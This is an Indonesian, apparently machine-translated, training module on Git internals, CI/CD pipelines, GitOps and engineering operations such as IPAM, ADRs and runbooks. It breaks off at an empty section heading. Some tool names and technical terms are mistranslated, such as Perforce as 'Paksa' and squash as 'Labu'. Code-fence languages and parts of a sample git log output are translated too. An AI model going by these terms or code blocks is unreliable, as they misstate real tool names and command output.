---
i18n:
  source: subjects/engineering-operations/m1-git-cicd-and-engineering-ops.md
  source_hash: 4744f315dfb5
  status: translated
---

# M1: Kontrol Versi, CI/CD, dan Operasi Rekayasa

> **Domain**: M — Kontrol Versi, CI/CD, dan Operasi Rekayasa  
> **Status**: `Drafting`  
> **Target Kompetensi**: Tingkat 1–5 (internal Git, alur kerja kolaboratif, pipeline CI/CD, IPAM, ADR, dokumentasi topologi, runbook, respons insiden)  
> **Prasyarat**: Sistem file & izin Linux, dasar-dasar SSH, sintaksis YAML/JSON/INI, subnetting dasar TCP/IP & CIDR

---

## 1. Pendahuluan dan Definisi Masalah

### 1.1 Apa Subjek Ini
Modul ini mencakup tiga pilar erat rekayasa sistem modern:
1. **Kontrol Versi Terdistribusi (Git)**: Penyimpanan kode sumber, infrastruktur-as-code (IaC), dan dokumentasi operasional yang dapat dialamatkan konten, memungkinkan riwayat deterministik, percabangan, verifikasi kriptografi, dan tinjauan kolaboratif.
2. **Integrasi Berkelanjutan dan Pengiriman/Penerapan Berkelanjutan (CI/CD)**: Alur otomatis yang membangun, menyatukan, menguji, memindai, mengemas, dan menerapkan perubahan dari kontrol versi ke lingkungan produksi dengan sumber yang dapat diulang.
3. **Operasi Rekayasa**: Disiplin operasional yang menjaga infrastruktur tetap terbaca, dapat diaudit, dan dapat dipulihkan—mencakup **Manajemen Alamat IP (IPAM)**, **Catatan Keputusan Arsitektur (ADR)**, **diagram topologi jaringan**, **runbook operasional**, **manajemen perubahan**, dan **postmortem tanpa cela**.

### 1.2 Masalah yang Mereka Selesaikan
Tanpa kontrol versi yang disiplin, CI/CD, dan dokumentasi operasional, infrastruktur akan terdegradasi menjadi **server kepingan salju** dan **pengetahuan suku**:
- **Penyimpangan konfigurasi & riwayat yang hilang**: Pengeditan manual pada host produksi (`/etc/nginx/nginx.conf.bak2`) tidak meninggalkan jejak audit *siapa* yang mengubah *apa*, *kapan*, atau *mengapa*, sehingga membuat dugaan rollback.
- **Integrasi neraka & "berfungsi di mesin saya"**: Perubahan yang belum diverifikasi digabungkan langsung ke dalam build jeda produksi, memperkenalkan regresi, atau membocorkan kredensial.
- **Mengatasi tabrakan & topologi tidak terdokumentasi**: Alokasi IP ad-hoc di spreadsheet menyebabkan blok CIDR yang tumpang tindih, duplikat IP gateway, dan pemadaman selama perluasan jaringan.
- **Amnesia arsitektur**: Insinyur masa depan merekayasa balik *mengapa* BGP atau PostgreSQL dikonfigurasi dengan cara tertentu karena trade-off tidak pernah dicatat.
- **Insiden yang berulang**: Menyalahkan operator ("kesalahan manusia") daripada memperbaiki kesenjangan sistemik pada peralatan, runbook, dan pagar pembatas akan menjamin pemadaman yang sama akan terulang kembali.

### 1.3 Alternatif dan Mengapa Git + Docs-as-Code Menang
| Era / Paradigma | Contoh Alat | Keterbatasan Dipecahkan dengan Pendekatan Modern |
| :--- | :--- | :--- |
| **VCS Lokal / Delta** | RCS, SCCS | Penguncian file satu mesin; tidak ada kolaborasi jaringan. |
| **VCS Terpusat** | CVS, Subversi (SVN), Paksa | Satu titik kegagalan di server pusat; percabangan/penggabungan itu mahal; offline tidak mungkin dilakukan. |
| **VCS Terdistribusi (DVCS)** | **Git**, Mercurial, Bazaar | Setiap klon adalah gudang penuh; O(1) percabangan lokal; integritas kriptografi melalui DAG yang dapat dialamatkan konten. |
| **Operasi Manual / Skrip** | `scp` + Bash ad-hoc, halaman wiki | Wiki menjadi tidak sinkron dengan kenyataan; penerapan manual tidak memiliki pengembalian atau asal atom. |
| **GitOps & Dokumen-sebagai-Kode** | Tindakan Git + GitHub / GitLab CI + Flux/ArgoCD + Mermaid/ADRs | Status infrastruktur, alur CI, data IPAM, dan dokumen arsitektur berada dalam alur kerja yang ditinjau dan diberi versi yang sama. |

---

## 2. Sejarah dan Terminologi

### 2.1 Keputusan Evolusi dan Desain
- **Git (2005)**: Dibuat oleh Linus Torvalds dalam 10 hari setelah proyek kernel Linux kehilangan akses gratis ke BitKeeper. Kendala desain utama: operasi terdistribusi, integritas kriptografi terhadap korupsi/gangguan diam-diam, percabangan/penggabungan non-linier dalam skala besar, dan kecepatan pada disk lokal. Daripada menyimpan delta file demi file seperti SVN, Git menyimpan **snapshots** dari seluruh pohon repositori sebagai objek yang tidak dapat diubah.
- **CI/CD (2000-an–2020-an)**: Berevolusi dari CruiseControl dan Jenkins (server build yang sangat penting dan dikonfigurasi dengan GUI) menjadi **Pipeline-as-Code** (`.gitlab-ci.yml`, `.github/workflows/*.yml`), runner berbasis container sementara, identitas beban kerja OIDC, dan **GitOps** (diciptakan oleh Weaveworks pada tahun 2017).
- **Operasi Teknik**: **ADRs** yang dipinjam (dipopulerkan oleh Michael Nygard pada tahun 2011), **Blameless Postmortems** (diadaptasi dari rekayasa faktor manusia penerbangan/kesehatan dan Google SRE), dan **NetBox/YAML IPAM** untuk menggantikan spreadsheet statis dan diagram Visio yang sudah usang.

### 2.2 Kontrol Versi, Arsitektur Pipeline, dan Disiplin Operasional
Rekayasa sistem modern mengoperasionalkan infrastruktur, kode, dan dokumentasi melalui kontrol versi deterministik dan rekonsiliasi otomatis:
- **Basis Data Objek yang Dapat Dialamatkan Konten (Content-Addressable Object Database)**: Lapisan penyimpanan internal Git yang berlokasi di `.git/objects/`. Objek di-hash secara kriptografis dan diindeks berdasarkan intisari SHA-1 atau SHA-256 (`OID`), menjadikan riwayat repositori tahan rusak dan tidak dapat diubah (immutable).
- **Primitif Objek Git (`Blob`, `Tree`, `Commit`)**: Tiga objek struktural fundamental. Sebuah **Blob** menyimpan byte file mentah tanpa metadata. Sebuah **Tree** memetakan nama file, mode eksekusi UNIX, dan OID blob/tree anak (mewakili direktori). Sebuah **Commit** merangkum pointer root tree, tautan commit induk, metadata penulis, dan tanda tangan kriptografi.
- **Referensi dan Pointer Simbolis (`Ref` & `HEAD`)**: Pointer ramah manusia yang dapat diubah (`refs/heads/main`) yang menyimpan hash objek 40 atau 64 karakter tertentu. `HEAD` adalah referensi simbolis yang menunjukkan cabang aktif atau status commit yang sedang diperiksa.
- **Index Staging (`.git/index`)**: Cache biner kritis yang menyimpan status pohon berikutnya yang diusulkan bersama metadata file `stat()`, memisahkan pengeditan direktori kerja dari pembuatan commit.
- **Directed Acyclic Graph (`DAG`)**: Struktur matematis riwayat Git yang dibentuk oleh commit yang merujuk ke commit induk langsungnya mundur dalam waktu, memfasilitasi isolasi cabang yang cepat dan penggabungan tiga arah (three-way merge).
- **Continuous Integration & Delivery (`CI` / `CD`)**: Pipeline pengiriman otomatis. CI memvalidasi setiap push kode melalui kompilasi, linting statis, pengujian unit, dan audit kerentanan. CD mengemas artefak yang diverifikasi dan mengorkestrasi promosi bertahap ke lingkungan target.
- **Infrastructure as Code yang Terekonsiliasi (`GitOps`)**: Model operasional di mana Git berfungsi sebagai satu-satunya sumber kebenaran untuk status sistem yang dideklarasikan. Pengontrol rekonsiliasi di dalam kluster terus mengaudit infrastruktur langsung dan mengonvergensikan perbedaan kembali ke garis dasar Git.
- **Manajemen Alamat IP (`IPAM`) & Architecture Decision Records (`ADR`)**: Sumber kebenaran operasional. Tim modern memelihara topologi jaringan dan alokasi subnet secara terprogram melalui NetBox atau definisi YAML terstruktur, sementara Architecture Decision Records mendokumentasikan keputusan teknis penting, pertukaran (trade-off), dan keputusan operasional dalam file markdown berversi yang tidak dapat diubah.
- **Runbook & Postmortem Bebas Menyalahkan**: Prosedur operasional untuk pemeliharaan atau failover, dilengkapi dengan tinjauan insiden terstruktur yang menganalisis perlindungan sistemik alih-alih kesalahan operator individual.

---

## 3. Dasar-dasar

### 3.1 Penyimpanan Beralamat Konten & Hashing Kriptografi
Git pada dasarnya adalah **sistem file yang dapat dialamatkan konten** yang dilapisi dengan UI VCS. Setiap objek diserialkan dengan header:

```text
<type> <size_in_bytes>\0<raw_content>
```


Misalnya, file yang berisi `hello\n` (6 byte) menjadi:

```text
blob 6\0hello\n
```

Git menghitung hash kriptografi (SHA-1 secara default, 160-bit / 40 karakter hex; atau SHA-256 ketika diinisialisasi dengan `--object-format=sha256`, 256-bit / 64 karakter hex), mengompresi payload dengan `zlib` (`deflate`), dan menulisnya ke `.git/objects/<first-2-hex>/<remaining-hex>`.

Karena OID bergantung pada urutan byte yang tepat (termasuk OID induk dalam penerapan):
- **Deduplikasi**: File identik di seluruh cabang atau penerapan berbagi satu objek blob.
- **Tamper Evidence**: Memodifikasi file historis, stempel waktu, atau penunjuk induk akan membatalkan OID penerapan dan setiap OID penerapan turunan di DAG.
- **Ketahanan Tabrakan SHA-1**: Setelah serangan SHAttered tahun 2017, Git memperkuat SHA-1 dengan `sha1dc` (deteksi tabrakan) dan memperkenalkan dukungan penuh SHA-256 (`extensions.objectFormat = sha256`).

### 3.2 Grafik Komit (DAG) dan Matematika Percabangan
Komit membentuk **Grafik Asiklik Terarah (DAG)** dengan ujung-ujungnya mengarah dari turunan ke induk:
- **Root commit**: 0 orang tua.
- **Komitmen normal**: 1 orang tua.
- **Gabungkan komit**: 2 induk atau lebih (gurita digabungkan jika >2).

**cabang** di Git bukanlah salinan file—ini adalah file teks 41-byte yang dapat diubah dan berisi OID penerapan. Memindahkan cabang (`git commit`, `git reset`) cukup memperbarui penunjuk itu.

#### Maju Cepat vs. Penggabungan 3 Arah vs. Rebase

```mermaid
flowchart LR
    subgraph "Fast-Forward Merge"
        A1((C1)) --> A2((C2)) --> A3((C3))
        style A3 fill:#d4edda,stroke:#28a745
    end
```

```mermaid
flowchart LR
    subgraph "3-Way Merge (Diverged)"
        B1((C1: Base)) --> B2((C2: main))
        B1 --> B3((C3: feat))
        B2 --> B4((C4: Merge))
        B3 --> B4
    end
```


- **Fast-Forward (`--ff`)**: Memungkinkan jika `main` merupakan nenek moyang langsung dari `feature`. Git cukup memajukan penunjuk `main` ke `C3` tanpa membuat komit gabungan.
- **Penggabungan 3 Arah (`--no-ff` atau divergen)**: Git menemukan **Leluhur Bersama Terendah (LCA)** `C1` (*basis penggabungan*) dan menghitung perbedaan 3 arah antara `C1` (basis), `C2` (milik kami), dan `C3` (milik mereka), menghasilkan komit penggabungan baru `C4` dengan dua orang tua (`C2` dan `C3`).
- **Rebase**: Memutar ulang komit dari `feature` (`C3`) ke ujung `main` (`C2`) dengan membuat objek komit baru (`C3'`) dengan OID baru dan `C2` sebagai induk. **Aturan Emas**: Jangan pernah melakukan rebase komit yang telah didorong ke cabang bersama yang menjadi dasar kerja orang lain, karena menulis ulang OID akan memaksa riwayat yang berbeda.

#### Pengorbanan Rekayasa: Rebase vs. Penggabungan (vs. Squash-and-Merge)

| Dimensi | Penggabungan 3 Arah (`--no-ff`) | Rebase (`git rebase`) | Labu-dan-Gabungkan |
| :--- | :--- | :--- | :--- |
| **Bentuk Sejarah** | Mempertahankan topologi cabang yang tepat dan batas-batas komit gabungan. | Rantai komit yang benar-benar linier; tidak ada penggabungan yang dilakukan. | Benar-benar linier; meruntuhkan seluruh PR menjadi 1 komit di `main`. |
| **`git bisect` & Kembalikan** | `git bisect` dapat mencapai komitmen fitur perantara yang rusak; mengembalikan PR adalah `git revert -m 1 <merge_oid>` tunggal. | Setiap komit dapat diuji dengan bersih jika komit bersifat atomik; mengembalikan fitur multi-komit memerlukan pengembalian rentang. | Komitmen atom tunggal per PR membuat `git bisect` dan `git revert` menjadi sepele. |
| **Tanda Tangan Kriptografi** | Mempertahankan tanda tangan komit pengembang asli tidak tersentuh. | Penulisan ulang melakukan OID, membuat tanda tangan lama tidak valid (harus ditandatangani ulang selama rebase). | Membuat komit baru yang ditandatangani oleh penempa/penggabungan, kehilangan tanda tangan komit individual. |
| **Resolusi Konflik** | Diselesaikan sekali dalam komit gabungan. | Mungkin memerlukan penyelesaian konflik berulang kali per komitmen yang diputar ulang (dimitigasi oleh `git rerere`). | Diselesaikan sekali pada waktu squash. |

**Aturan Keputusan:** Gunakan **Merge (`--no-ff`)** untuk cabang rilis dan lingkungan teregulasi yang memerlukan asal komitmen yang tidak dapat diubah; gunakan **Rebase** secara lokal untuk membersihkan cabang fitur sebelum membuka PR; gunakan **Squash-and-Merge** pada tim yang bergerak cepat dengan PR sebagai unit peninjauan dan pengembalian.

### 3.3 Model Saluran Pipa CI/CD
Pipeline CI/CD adalah **tugas DAG deterministik dan tanpa kewarganegaraan** yang dipicu oleh peristiwa VCS (`push`, `pull_request`, `tag`, `schedule`):

```text
[Commit / PR] -> [Build & Unit Test] -> [Lint & SAST/SCA] -> [Package & Sign (OCI/SBOM)] -> [Deploy Staging] -> [Gate / Canary -> Prod]
```


Prinsip utama:
- **Verifikasi Shift-Kiri**: Tangkap sintaksis, lint, kebocoran rahasia, dan kegagalan pengujian unit dalam hitungan detik sebelum ditinjau oleh manusia.
- **Buat Sekali, Terapkan Banyak**: Kompilasi/kemas artefak yang tidak dapat diubah (misalnya, gambar OCI yang direferensikan oleh intisari `@sha256:...`) satu kali, lalu promosikan intisari yang tepat tersebut ke seluruh pementasan dan produksi.
- **Idempotency & Ephemerality**: Pelari memulai dari keadaan bersih sehingga build tidak pernah bergantung pada file ruang kerja yang tersisa.

### 3.4 Landasan Operasi Rekayasa
- **IPAM**: Memperlakukan ruang IP sebagai sumber daya hierarkis yang terbatas (`Aggregate -> Supernet/Prefix -> Subnet -> IP Address`), yang dicakup oleh **VRF** (Virtual Routing and Forwarding) untuk memungkinkan RFC 1918 digunakan kembali di seluruh penyewa/lingkungan terisolasi tanpa benturan.
- **Docs-as-Code**: Artefak operasional (ADR, diagram topologi, runbook) ada di Git, menjalani tinjauan PR, dan divalidasi oleh linter CI (Sintaks Markdown, YAML, Mermaid).

---

## 4. Arsitektur

### 4.1 Tata Letak Repositori Git (`.git/`)

```text
.git/
├── HEAD                  # Symbolic ref: "ref: refs/heads/main" (or raw OID if detached)
├── config                # Repository-local configuration (INI format)
├── description           # Used by gitweb
├── index                 # Binary staging area (DIRC)
├── hooks/                # Client/server-side hook scripts (pre-commit, pre-receive, etc.)
├── info/
│   ├── exclude           # Local-only gitignore patterns
│   └── refs              # Dumb HTTP protocol ref cache
├── logs/                 # Reflogs (local history of where HEAD and branches pointed)
│   ├── HEAD
│   └── refs/heads/main
├── objects/
│   ├── info/             # Alternates, commit-graph, packs list
│   ├── pack/             # Compressed packfiles (.pack) and indexes (.idx)
│   └── [00-ff]/          # Loose objects (2-char prefix directory + 38-char filename)
└── refs/
    ├── heads/            # Local branches
    ├── remotes/          # Remote-tracking branches (e.g., origin/main)
    └── tags/             # Lightweight and annotated tag pointers
```


### 4.2 Model Data Empat Objek Git

```mermaid
flowchart TD
    TAG["Tag Object (v1.0.0)\nobject: C2\ntagger: Alice\nPGP/SSH sig"] --> C2
    HEAD["HEAD -> refs/heads/main"] --> C2
    C2["Commit C2\ntree: T2\nparent: C1\nauthor: Bob"] --> C1["Commit C1\ntree: T1\nparent: (none)"]
    C2 --> T2["Tree T2\n100644 blob B2 README.md\n040000 tree T3 src/"]
    T2 --> B2["Blob B2\n'# Project...'"]
    T2 --> T3["Tree T3\n100644 blob B3 main.py"]
    T3 --> B3["Blob B3\n'print(1)'"]
```


### 4.3 Arsitektur Bidang Kontrol CI/CD & GitOps

```mermaid
flowchart LR
    Dev["Engineer (SSH/GPG Signed Commit)"] -->|git push| Git["Git Forge (GitHub/GitLab/Gitea)"]
    Git -->|Webhook / Event| Runner["CI Runner (Ephemeral Container/VM)"]
    Runner -->|OIDC Token Exchange| Cloud["Cloud / Vault / Registry"]
    Runner -->|Push Signed OCI + SBOM| Reg["Artifact Registry"]
    GitOps["GitOps Controller (Flux/ArgoCD)"] -->|Poll/Watch Config Repo| Git
    GitOps -->|Reconcile Desired State| Cluster["Production Infrastructure / K8s"]
```


- **CD berbasis push**: Pelari CI mengautentikasi ke server target (melalui SSH atau OIDC) dan mendorong perubahan. Sederhana, namun pelari CI memiliki kredensial penerapan yang luas.
- **GitOps berbasis tarikan**: Pengontrol dalam klaster (ArgoCD, Flux) menarik manifes yang ditandatangani dari Git dan merekonsiliasi penyimpangan secara terus-menerus. Kredensial produksi tidak pernah meninggalkan lingkungan target.

### 4.4 Pertukaran Arsitektur & Rekayasa Monorepo vs. Polyrepo
| Dimensi | Monorepo | Polirepo |
| :--- | :--- | :--- |
| **Perubahan Lintas Layanan Atom** | Komit tunggal memperbarui skema API + semua konsumen. | Memerlukan PR multi-repo yang terkoordinasi dan rilis berversi. |
| **Kontrol Akses** | Kasar di tingkat repo; bergantung pada `CODEOWNERS` dan aturan jalur. | ACL per-repositori asli dan perlindungan cabang. |
| **Kompleksitas CI/CD** | Memerlukan pemicu yang difilter jalur, grafik target yang terpengaruh, dan cache jarak jauh. | Saluran pipa per-repo sederhana; pengujian integrasi ujung ke ujung yang lebih sulit. |
| **Penskalaan Git** | Memerlukan pembayaran yang jarang, klon parsial (`--filter=blob:none`), grafik komit. | Repo kecil; `git status` cepat dan klon secara default. |
| **Radius Ledakan & Otonomi** | Masalah antrean/peralatan CI bersama dapat memblokir semua tim; menegakkan standar terpadu. | Tim memilih irama rilis independen, bahasa, dan alat CI, dengan mengorbankan penyimpangan ketergantungan. |

**Aturan Pengambilan Keputusan:** Pilih **Monorepo** ketika layanan yang digabungkan erat berbagi skema/pustaka dan organisasi dapat berinvestasi dalam tata kelola CI dan `CODEOWNERS` yang difilter jalur (misalnya, infrastruktur terpadu sebagai kode + IPAM + repo Ansible/Terraform). Pilih **Polyrepo** ketika tim independen memiliki layanan yang digabungkan secara longgar dengan kepatuhan ketat/batas ACL atau siklus hidup rilis yang berbeda.

---

## 5. Mekanisme Internal

### 5.1 Objek Longgar, Kompresi zlib, dan File Paket
Saat Anda menjalankan `git add file.txt`, Git melakukan hash terhadap `blob <len>\0<bytes>`, mengompresnya melalui `zlib` (`Z_BEST_SPEED` atau `core.compression` yang dikonfigurasi), dan menulisnya secara atom menggunakan file sementara + panggilan sistem `rename(2)` ke `.git/objects/XX/YYYY...`.

Menyimpan ribuan snapshot lengkap sebagai objek lepas akan membuang-buang ruang disk. Secara berkala (`git gc` atau `git repack -a -d`), Git mengemas objek ke dalam **packfiles** (`.git/objects/pack/pack-<hash>.pack` + `.idx`):
- Objek diurutkan berdasarkan jenis, nama file, dan ukuran sehingga versi serupa berada berdekatan.
- **Kompresi delta**: Daripada menyimpan dua blob berukuran 100 KB, Git menyimpan versi terbaru dalam versi lengkap dan versi lama sebagai delta biner (instruksi `OFS_DELTA` atau `REF_DELTA`: `COPY` + `INSERT`).
- **Indeks Paket (`.idx`)**: Peta mengurutkan OID ke offset byte di dalam `.pack` menggunakan tabel fanout 256 entri untuk pencarian biner O(log N), menghindari pemindaian linier.
- **Reachability Bitmaps (`.bitmap`)**: Bitset yang telah dihitung sebelumnya mempercepat enumerasi objek `git clone` dan `git fetch` di server yang sibuk.

### 5.2 Indeks (`.git/index`) dan Cache `stat()`
Indeks adalah file biner yang diawali dengan tanda tangan ajaib 4-byte `DIRC` (Cache Direktori), nomor versi (2, 3, atau 4), dan jumlah entri. Setiap entri mencatat:
- `ctime`, `mtime`, `dev`, `ino`, `mode`, `uid`, `gid`, `file size` (dari `lstat(2)`)
- Objek OID (20 atau 32 byte)
- Bendera + jalur relatif

Saat Anda menjalankan `git status`, Git memanggil `lstat(2)` pada file pohon yang berfungsi dan membandingkan `mtime`/`size`/`ino` dengan indeks. Jika tidak diubah, Git **melewatkan** pembacaan dan hashing file—membuat `git status` cepat bahkan pada repositori besar.

### 5.3 Referensi, `HEAD`, `packed-refs`, dan Reflog
- **`HEAD`**: Biasanya berisi `ref: refs/heads/main\n`. Saat Anda checkout OID atau tag komit mentah (`git checkout v1.0.0`), `HEAD` berisi OID 40/64-hex secara langsung (**HEAD terpisah**). Komit baru memperbarui `HEAD` secara langsung, bukan cabang mana pun, mempertaruhkan pengumpulan sampah setelah Anda beralih.
- **`packed-refs`**: Repositori dengan ribuan tag/cabang menggabungkan file ref yang longgar ke dalam `.git/packed-refs` untuk menghindari ribuan panggilan sistem `open(2)`/`read(2)`. Referensi yang longgar di `.git/refs/` selalu menimpa `packed-refs`.
- **Reflogs (`.git/logs/`)**: Log tambahan khusus lokal yang mencatat setiap pergerakan `HEAD` dan referensi cabang (misalnya, `reset`, `rebase`, `checkout`). Reflog adalah jaring pengaman utama untuk memulihkan komitmen yang "hilang" sebelum `git gc` memangkas objek yang tidak dapat dijangkau (kedaluwarsa default: 90 hari untuk dapat dijangkau, 30 hari untuk tidak dapat dijangkau melalui `gc.reflogExpireUnreachable`).

### 5.4 Protokol Transportasi Jaringan (HTTP & SSH Cerdas)
Git menggunakan negosiasi paket dua fase:
1. **Penemuan**: Referensi server kueri klien (`git-upload-pack` untuk pengambilan/klon, `git-receive-pack` untuk push).
2. **Negosiasi & Transfer Paket**: Klien mengirimkan jalur `want <oid>` dan `have <oid>` sehingga server menghitung kumpulan minimal objek yang hilang, menghasilkan file paket tipis dengan cepat, dan mengalirkannya melalui badan `stdout`/HTTP dengan multipleksing sideband (saluran 1: paket data, saluran 2: kemajuan `stderr`, saluran 3: fatal kesalahan).

### 5.5 Siklus Hidup Eksekusi CI/CD & Federasi OIDC
1. **Pemicu & Checkout**: Repo klon pelari (seringkali `--depth=1` dangkal atau sebagian) pada penerapan SHA yang tepat.
2. **Isolasi Kontainer**: Setiap tugas berjalan di kontainer OCI baru atau microVM (misalnya, Firecracker) dengan ruang kerja terpasang.
3. **OIDC Token Exchange**: Daripada menyimpan kunci AWS/GCP/Vault yang berumur panjang dalam rahasia CI, bidang kontrol CI menandatangani JWT yang berumur pendek (`sub`, `repository`, `ref`, `environment`) menggunakan kunci penerbit OIDC-nya. Pelari menukarkan JWT ini dengan Cloud STS/Vault untuk kredensial cakupan sementara.

---

## 6. Ketergantungan

| Komponen | OS yang Diperlukan / Ketergantungan Eksternal | Mengapa Diperlukan |
| :--- | :--- | :--- |
| **`git` CLI** | `zlib`, `libcurl` (HTTPS), `openssl`/`gnutls`, `expat` (WebDAV), `pcre2` (regex), `openssh-client` | Kompresi objek, transport HTTPS, TLS/crypto, regex grep, transport SSH (subproses `ssh`). |
| **Penandatanganan Komit/Tag** | `gnupg` (`gpg`) atau `openssh-client` (`ssh-keygen` ≥ 8.2) | Pembuatan tanda tangan kriptografi dan verifikasi terhadap toko kepercayaan / `allowedSignersFile`. |
| **Server Git (SSH)** | `openssh-server`, pengguna `git` khusus, `git-shell` | Shell login terbatas hanya mengizinkan `git-upload-pack`, `git-receive-pack`, `git-upload-archive`. |
| **Pelari CI/CD** | Waktu proses kontainer (`docker` / `podman` / `containerd`), HTTPS keluar (443) untuk menempa & mendaftarkan, DNS | Eksekusi pekerjaan yang terisolasi, menarik gambar build, melaporkan log dan artefak pekerjaan. |
| **Dokumen-sebagai-Kode / IPAM** | Linter Python/Node/Go (`yamllint`, `markdownlint`, `mermaid-cli` atau `mkdocs`), NetBox/PostgreSQL (jika IPAM dinamis) | Validasi sintaksis otomatis untuk konfigurasi, topologi, ADR, dan pemeriksaan keunikan awalan. |

---

## 7. Antarmuka Baris Perintah

### 7.1 Referensi Cepat 13 Dimensi (Alat `git` dan `gh` / CI)

#### `git` (Ringkasan 13 Dimensi)
1. **Identitas biner:** `/usr/bin/git` (pkg `git` di Debian/Ubuntu, `git-core`/`git` di RHEL/Rocky/Fedora).
2. **Tujuan:** Alur kerja **porselen** tingkat tinggi (percabangan, penggabungan, rebasing, dorongan) dan primitif **pemipaan** tingkat rendah (manipulasi objek/pohon/indeks/ref).
3. **Tata bahasa sintaksis:** `git [-C <path>] [-c <name>=<value>] [--git-dir=<path>] [--work-tree=<path>] <command> [<args>]` (`--` memisahkan referensi dari jalur).
4. **Opsi & pengubah utama:** `-C <dir>`, `-c key=val`, `--no-pager` (`-P`), `log --oneline --graph --decorate`, `status -sb`, `cat-file -p <oid>`, `rev-parse HEAD`, `reset --soft|--mixed|--hard`.
5. **Input:** Refspesifikasi, OID, jalur, aliran patch melalui `stdin`; env vars (`GIT_DIR`, `GIT_WORK_TREE`, `GIT_SSH_COMMAND`, `GIT_TRACE=1`); hierarki konfigurasi (`/etc/gitconfig`, `~/.gitconfig`, `.git/config`).
6. **Output:** `stdout` (perbedaan, log, `--porcelain=v2`, `-z` NUL-dibatasi); `stderr` (kemajuan, sideband jarak jauh `remote: ...`, kesalahan fatal).
7. **Efek samping:** Mutasi `.git/objects/`, `.git/index`, `.git/refs/`, `.git/HEAD`, `.git/logs/`, dan pohon kerja; `git push` memutasi referensi jarak jauh dan memicu kait/CI.
8. **Izin:** Pengguna yang tidak memiliki hak istimewa; `safe.directory` memeriksa blok yang beroperasi pada repo yang dimiliki oleh UID berbeda.
9. **Status keluar:** `0` sukses; `1` non-fatal (`diff --exit-code` menemukan perbedaan, konflik `merge`, `grep` tidak cocok); `128` fatal (bukan repo, ref tidak valid, kegagalan autentikasi, `index.lock`, `safe.directory`); Kesalahan sintaksis `129` CLI.
10. **Verifikasi:** `git fsck --full`, `git rev-parse --verify <ref>`, `git log --show-signature -1`.
11. **Diagnosis kesalahan:** `dubious ownership` → `safe.directory`; `non-fast-forward` → `git fetch` + `rebase`/`merge`; `index.lock: File exists` → verifikasi tidak ada PID `git` yang aktif, lalu hapus kunci.
12. **Penemuan:** `git help <cmd>`, `man git-<cmd>`, `git <cmd> -h`, `apropos git`.
13. **Catatan distribusi:** RHEL 8 mengirimkan Git yang lebih lama (2.31/2.39) tanpa penandatanganan SSH (`>= 2.34`) atau `zdiff3` (`>= 2.35`).

#### `gh` & `actionlint` (Ringkasan 13 Dimensi)
- **`gh`** (`/usr/bin/gh`, pkg `gh` dari repo / EPEL GitHub CLI):
  - **Tujuan:** Mengelola PR GitHub, masalah, rahasia OIDC/repo, dan alur kerja Tindakan GitHub yang dijalankan dari terminal atau skrip CI.
  - **Sintaks:** `gh <command> <subcommand> [FLAGS]` (mis., `gh pr create`, `gh run watch`, `gh api`).
  - **Masukan/Keluaran:** Membaca `GH_TOKEN` / `~/.config/gh/hosts.yml`; mendukung `--json <fields>` + `--jq <expr>` untuk skrip deterministik.
  - **Status keluar:** `0` sukses; kesalahan `1`; Perintah `2` dibatalkan; Otentikasi `4` diperlukan.
- **`actionlint`** (`/usr/local/bin/actionlint`, biner Go mandiri):
  - **Tujuan:** Penganalisis statis untuk `.github/workflows/*.yml` (memvalidasi skema YAML, tipe ekspresi `${{ ... }}`, label runner, dan skrip shell `run:` yang disematkan melalui `shellcheck`).
  - **Status keluar:** `0` valid; Kesalahan serat `1` ditemukan; `2` CLI/kesalahan file.

---

### 7.2 Pedagogi Komando Utama (10 Bagian Penyelaman Mendalam)

#### 7.2.1 `git`
- **SEBUAH. Masalah & Motivasi:** Salinan file ad-hoc (`file.conf.bak`) tidak dapat menjawab siapa yang mengubah sebuah baris, mengapa baris tersebut berubah, atau cara mengembalikan perubahan multi-file secara atomik di seluruh basis kode. `git` menyelesaikan masalah ini dengan DAG yang dapat dialamatkan konten kriptografis, percabangan `O(1)` lokal, dan penggabungan/rebasing 3 arah deterministik.
- **B. Identitas Perintah:** `/usr/bin/git` (`git` / `git-core`). Dikirim ke subperintah bawaan atau `git-*` di bawah `/usr/lib/git-core/` (atau `/usr/libexec/git-core/` di RHEL).
- **C. Tata Bahasa Sintaks:**
  ```teks
  git [-C <jalur>] [-c <kunci>=<nilai>] <subperintah> [<opsi-subperintah>] [--] [<spesifikasi jalur>...]
  ```
- **D. Penjelasan Token demi Token:**
  ``` pesta
  git -C /srv/infra -c merge.conflictStyle=zdiff3 rebase --onto origin/main feat/base feat/ipam
  ```
  - `git`: Memanggil operator Git.
  - `-C /srv/infra`: Opsi global (harus mendahului `<subcommand>`) mengubah direktori ke `/srv/infra` sebelum mengeksekusi.
  - `-c merge.conflictStyle=zdiff3`: Mengganti `.gitconfig` untuk pemanggilan tunggal ini sehingga konflik apa pun menampilkan konteks dasar umum `|||||||`.
  - `rebase`: Pemutaran ulang subperintah dilakukan ke basis baru.
  - `--onto origin/main`: Menentukan komit induk target baru (`origin/main`) dan bukan `feat/base`.
  - `feat/base feat/ipam`: Rentang penerapan `(feat/base .. feat/ipam]`—pemutaran ulang hanya dilakukan pada `feat/ipam` yang *tidak* dapat dijangkau dari `feat/base` ke `origin/main`.
- **E. Analisis Keputusan Teknik:**
  - *Mengapa `git switch` / `git restore` vs `git checkout`?* `git checkout` kelebihan beban (berganti cabang *dan* menimpa file pohon kerja bergantung pada argumen). `git switch <branch>` dan `git restore <file>` memisahkan navigasi cabang dari pemulihan file yang merusak, mencegah kehilangan data yang tidak disengaja.
  - *Mengapa `git push --force-with-lease` dan bukannya `--force`?* Setelah rebase lokal, `--force` secara membabi buta menimpa cabang jarak jauh bahkan jika rekan setimnya mendorong penerapan baru; `--force-with-lease` dibatalkan jika referensi jarak jauh tidak cocok dengan referensi pelacakan `origin/<branch>` lokal Anda.
- **F. Semantik Input/Output:**
  - Bendera skrip yang dapat diurai mesin: `git status --porcelain=v2 -z` (jalur yang diakhiri NUL aman untuk nama file dengan spasi/baris baru), `git for-each-ref --format='%(refname:short) %(objectname:short)'`.
  - Kode keluar: `0` sukses; `1` diperkirakan kondisi tidak fatal (`git diff --exit-code` atau konflik penggabungan); Kesalahan fatal `128` (`safe.directory`, repo hilang, `index.lock`).
- **G. Eksekusi & Pengamatan yang Dapat Direproduksi:**
  ```teks
  $ git -c merge.conflictStyle=zdiff3 log --oneline --graph --decorate -n 4
  * 9f3a1c2 (HEAD -> feat/ipam) ipam: alokasikan 10.10.3.0/24 untuk pemantauan
  * Dokumen 4b7d8e1 (asal/utama, utama): tambahkan wireguard mesh ADR-0002
  * 1c2d3e4 ipam: awalan prod vrf awal
  ```
- **H. Variasi & Contoh Kontra:**
